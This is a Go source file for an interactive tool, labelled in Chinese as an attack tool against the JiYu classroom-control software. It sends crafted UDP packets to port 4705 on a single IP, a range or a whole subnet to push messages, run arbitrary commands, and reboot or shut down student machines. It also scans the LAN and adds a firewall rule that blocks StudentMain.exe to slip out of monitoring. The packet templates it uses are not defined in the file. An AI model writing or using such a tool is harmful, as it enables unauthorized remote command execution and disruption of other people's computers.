package main

import (
	"bufio"
	"fmt"
	"net"
	"os"
	"os/exec"
	"regexp"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"time"
)

// formatB4Send 将内容格式化为无 BOM 的 UTF-16LE 编码字节数组
func formatB4Send(content string) []byte {
	runes := []rune(content)
	res := make([]byte, len(runes)*2)
	for i, r := range runes {
		res[i*2] = byte(r & 0xFF)
		res[i*2+1] = byte(r >> 8)
	}
	return res
}

// getIP 解析传入的 IP 字符串，支持单个 IP、IP 段 (192.168.1.1-50) 和 CIDR (/24)
func getIP(ipStr string) []string {
	var targetHost []string
	if !strings.Contains(ipStr, ".") {
		fmt.Println("\n输入的 IP 格式错误。")
		os.Exit(0)
	}
	if strings.Contains(ipStr, "-") {
		parts := strings.Split(ipStr, "-")
		if len(parts) != 2 {
			return targetHost
		}
		ipBase := parts[0]
		endPart := parts[1]
		endIP, _ := strconv.Atoi(endPart)
		if endIP > 254 {
			endIP = 254
		}
		baseParts := strings.Split(ipBase, ".")
		startIP, _ := strconv.Atoi(baseParts[3])
		for i := startIP; i <= endIP; i++ {
			baseParts[3] = strconv.Itoa(i)
			targetHost = append(targetHost, strings.Join(baseParts, "."))
		}
	} else if strings.Contains(ipStr, "/24") {
		baseParts := strings.Split(strings.Split(ipStr, "/")[0], ".")
		for i := 1; i <= 254; i++ {
			baseParts[3] = strconv.Itoa(i)
			targetHost = append(targetHost, strings.Join(baseParts, "."))
		}
	} else {
		targetHost = append(targetHost, ipStr)
	}
	return targetHost
}

// pkgSendlist 将命令类型与内容打包为完整的极域可接收数据包
func pkgSendlist(cmdtype, content string) []byte {
	arrs := formatB4Send(content)
	var result []byte
	if cmdtype == "-msg" {
		result = make([]byte, len(store0))
		copy(result, store0)
		index := 56
		for _, elem := range arrs {
			if index < len(result) {
				result[index] = elem
				index++
			}
		}
	} else if cmdtype == "-c" {
		result = make([]byte, len(store1))
		copy(result, store1)
		index := 578
		for _, elem := range arrs {
			if index < len(result) {
				result[index] = elem
				index++
			}
		}
	}
	return result
}

// sendPayloads 发送 UDP 数据包到指定目标
func sendPayloads(sendList [][]byte, targetIP string, port int, loops int, interval int) {
	if len(sendList) == 0 {
		fmt.Println("[-] 错误：没有可发送的数据包。")
		return
	}
	targets := getIP(targetIP)
	
	for times := 0; times < loops; times++ {
		for _, ip := range targets {
			addr := fmt.Sprintf("%s:%d", ip, port)
			conn, err := net.Dial("udp", addr)
			if err != nil {
				continue
			}
			for _, payload := range sendList {
				conn.Write(payload)
			}
			conn.Close()
		}
		if loops == 1 {
			fmt.Println("发送成功！")
			return
		}
		fmt.Printf("第 %d 次执行完毕\n", times+1)
		if times != loops-1 {
			time.Sleep(time.Duration(interval) * time.Second)
		}
	}
}

// singleCommand 执行针对本机或极域环境的特殊命令
func singleCommand(cmd string) {
	if cmd == "g" {
		addrs, err := net.InterfaceAddrs()
		if err == nil {
			fmt.Println("\n本机的 IP 地址有:")
			for _, addr := range addrs {
				if ipnet, ok := addr.(*net.IPNet); ok && !ipnet.IP.IsLoopback() {
					if ipnet.IP.To4() != nil {
						fmt.Println(ipnet.IP.String())
					}
				}
			}
		}
		if runtime.GOOS == "windows" {
			out, _ := exec.Command("cmd", "/c", "tasklist|find \"Student\"").Output()
			if len(out) > 0 {
				fmt.Println("\n检测到学生端进程:")
				fmt.Println(string(out))
			} else {
                fmt.Println("\n本地未检测到学生端进程。")
            }
		} else {
			fmt.Println("\n提示：学生端端口检测仅在 Windows 上受支持。")
		}
	} else if cmd == "break" {
		if runtime.GOOS == "windows" {
			exec.Command("sc", "config", "MpsSvc", "start=", "auto").Run()
			exec.Command("net", "start", "MpsSvc").Run()
			exec.Command("netsh", "advfirewall", "set", "allprofiles", "state", "on").Run()
			exec.Command("netsh", "advfirewall", "firewall", "set", "rule", "name=\"StudentMain.exe\"", "new", "action=block").Run()
			fmt.Println("已脱离屏幕控制（启用防火墙隔离）。")
		} else {
			fmt.Println("[-] 脱离控制功能仅限 Windows 系统使用。")
		}
	} else if cmd == "continue" {
		if runtime.GOOS == "windows" {
			exec.Command("netsh", "advfirewall", "firewall", "set", "rule", "name=\"StudentMain.exe\"", "new", "action=allow").Run()
			fmt.Println("已恢复屏幕控制。")
		} else {
			fmt.Println("[-] 恢复控制功能仅限 Windows 系统使用。")
		}
	}
}

// lanToolWithNames 扫描局域网内的活动 IP 及其计算机名称
func lanToolWithNames() {
	fmt.Println("[+] 正在扫描局域网内设备（解析主机名可能需要几秒钟）...")
	var out []byte
	if runtime.GOOS == "windows" {
		out, _ = exec.Command("arp", "-a").CombinedOutput()
	} else {
		out, _ = exec.Command("arp", "-n").CombinedOutput()
	}
	
	re := regexp.MustCompile(`\b(?:\d{1,3}\.){3}\d{1,3}\b`)
	ips := re.FindAllString(string(out), -1)
	
	ipMap := make(map[string]bool)
	var uniqueIps []string
	for _, ip := range ips {
		// 忽略广播或多播地址
		if ip == "255.255.255.255" || strings.HasPrefix(ip, "224.") || strings.HasPrefix(ip, "239.") {
			continue
		}
		if !ipMap[ip] {
			ipMap[ip] = true
			uniqueIps = append(uniqueIps, ip)
		}
	}

	var wg sync.WaitGroup
	var mu sync.Mutex
	results := make(map[string]string)

	for _, ip := range uniqueIps {
		wg.Add(1)
		go func(ipAddr string) {
			defer wg.Done()
			names, err := net.LookupAddr(ipAddr)
			name := "未知"
			if err == nil && len(names) > 0 {
				name = strings.TrimRight(names[0], ".")
			}
			mu.Lock()
			results[ipAddr] = name
			mu.Unlock()
		}(ip)
	}
	wg.Wait()
	
	fmt.Printf("%-20s %s\n", "IP 地址", "计算机名 (NetBIOS/DNS)")
	fmt.Println(strings.Repeat("-", 50))
	for _, ip := range uniqueIps {
		fmt.Printf("%-20s %s\n", ip, results[ip])
	}
}

// displayMenu 打印交互式主菜单
func displayMenu() string {
	menu := `
==================== 极域 UDP 攻击工具 (Go 跨平台版) ====================
1. 发送消息 (-msg)
2. 执行命令 (-c)
3. 高级选项 (-e) [r: 重启, s: 关机, g: 获取信息, break: 脱离控制, continue: 恢复控制]
4. 局域网探测 - 列出局域网内活跃 IP 及计算机名
5. 退出程序
=========================================================================
`
	fmt.Print(menu)
	fmt.Print("请输入您的选择 (1-5): ")
	reader := bufio.NewReader(os.Stdin)
	choice, _ := reader.ReadString('\n')
	return strings.TrimSpace(choice)
}

func promptAndExecute(choice string, reader *bufio.Reader) {
    if choice == "3" {
		fmt.Print("请输入要执行的高级选项 (r/s/g/break/continue): ")
		opt, _ := reader.ReadString('\n')
		opt = strings.TrimSpace(opt)
		if opt == "g" || opt == "break" || opt == "continue" {
			singleCommand(opt)
            return
		}
    }

	fmt.Print("请输入目标 IP 地址 (支持单IP如 192.168.1.10，范围如 192.168.1.10-50，或网段 192.168.1.0/24): ")
	ipInput, _ := reader.ReadString('\n')
	ipInput = strings.TrimSpace(ipInput)
	if ipInput == "" {
		fmt.Println("[-] IP 地址不能为空")
		return
	}

	fmt.Print("请输入目标端口 [默认回车为 4705]: ")
	portInput, _ := reader.ReadString('\n')
	portInput = strings.TrimSpace(portInput)
	port := 4705
	if portInput != "" {
		port, _ = strconv.Atoi(portInput)
	}

	switch choice {
	case "1":
		fmt.Print("请输入要发送的消息内容: ")
		msg, _ := reader.ReadString('\n')
		msg = strings.TrimSpace(msg)
		fmt.Print("发送循环次数 [默认回车为 1 次]: ")
		loopsStr, _ := reader.ReadString('\n')
		loops := 1
		if strings.TrimSpace(loopsStr) != "" {
			loops, _ = strconv.Atoi(strings.TrimSpace(loopsStr))
		}
		sendList := [][]byte{pkgSendlist("-msg", msg)}
		sendPayloads(sendList, ipInput, port, loops, 22)
	case "2":
		fmt.Print("请输入要执行的命令: ")
		cmd, _ := reader.ReadString('\n')
		cmd = strings.TrimSpace(cmd)
		sendList := [][]byte{pkgSendlist("-c", cmd)}
		sendPayloads(sendList, ipInput, port, 1, 22)
	case "3":
		// 'opt' 已经在函数开头处理了 g, break, continue。这里处理 'r' (重启) 和 's' (关机)。
	}
}

func main() {
	reader := bufio.NewReader(os.Stdin)

	for {
		choice := displayMenu()
		if choice == "5" {
			fmt.Println("退出程序。")
			break
		}
		if choice == "4" {
			lanToolWithNames()
			continue
		}

		if choice == "1" || choice == "2" {
            promptAndExecute(choice, reader)
		} else if choice == "3" {
            fmt.Print("请输入要执行的高级选项 (r/s/g/break/continue): ")
            opt, _ := reader.ReadString('\n')
            opt = strings.TrimSpace(opt)
            if opt == "g" || opt == "break" || opt == "continue" {
                singleCommand(opt)
                continue
            } else if opt == "r" || opt == "s" {
                fmt.Print("请输入目标 IP 地址 (单IP、范围或网段/24): ")
                ipInput, _ := reader.ReadString('\n')
                ipInput = strings.TrimSpace(ipInput)
                if ipInput == "" {
                    fmt.Println("[-] IP 地址不能为空")
                    continue
                }

                fmt.Print("请输入目标端口 [默认回车为 4705]: ")
                portInput, _ := reader.ReadString('\n')
                portInput = strings.TrimSpace(portInput)
                port := 4705
                if portInput != "" {
                    port, _ = strconv.Atoi(portInput)
                }
                
                if opt == "r" {
                    sendList := [][]byte{store2}
                    sendPayloads(sendList, ipInput, port, 1, 22)
                } else if opt == "s" {
                    sendList := [][]byte{store3}
                    sendPayloads(sendList, ipInput, port, 1, 22)
                }
            } else {
                fmt.Println("[-] 无效的高级选项。")
            }
        } else {
			fmt.Println("无效的选择，请重新输入。")
		}
	}
}
